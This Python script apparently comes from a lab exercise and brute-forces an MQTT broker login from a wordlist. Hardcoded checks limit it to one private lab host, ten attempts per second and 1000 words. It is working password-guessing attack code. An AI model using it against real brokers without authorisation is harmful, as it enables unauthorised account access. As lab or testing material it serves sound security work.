#!/usr/bin/env python3
"""Rate-capped MQTT password guessing for the P13 lab (scope: <=10 attempts/s, <=1000 words)."""
import argparse, threading, time
import paho.mqtt.client as mqtt

MAX_RATE, MAX_WORDS = 10, 1000                 # limits from the approved scope
p = argparse.ArgumentParser()
p.add_argument("--host", default="192.168.128.10")
p.add_argument("--port", type=int, default=1883)
p.add_argument("--user", required=True)
p.add_argument("--wordlist", required=True)
p.add_argument("--rate", type=float, default=10, help="attempts per second")
a = p.parse_args()

if a.host != "192.168.128.10":
    raise SystemExit("target outside approved scope")
if a.rate > MAX_RATE:
    raise SystemExit(f"rate exceeds approved scope ({MAX_RATE}/s)")
words = [w.rstrip("\n") for w in open(a.wordlist, encoding="latin-1")]
if len(words) > MAX_WORDS:
    raise SystemExit(f"wordlist exceeds approved scope ({MAX_WORDS} entries)")

def attempt(i, password):
    """Return True if the broker accepts user/password (CONNACK success)."""
    done, ok = threading.Event(), {"v": False}
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id=f"bf-{i}")
    c.username_pw_set(a.user, password)
    def on_connect(cl, userdata, flags, rc, props):
        ok["v"] = not rc.is_failure
        done.set()
    c.on_connect = on_connect
    try:
        c.connect(a.host, a.port, keepalive=10)
    except OSError:
        return False
    c.loop_start()
    done.wait(5)
    c.loop_stop()
    c.disconnect()
    return ok["v"]

start = time.time()
for i, pw in enumerate(words, 1):
    t0 = time.time()
    if attempt(i, pw):
        print(f"FOUND user={a.user} password={pw} after {i} attempts in {time.time()-start:.1f} s")
        break
    time.sleep(max(0.0, 1.0 / a.rate - (time.time() - t0)))
else:
    print(f"not found in {len(words)} attempts ({time.time()-start:.1f} s)")
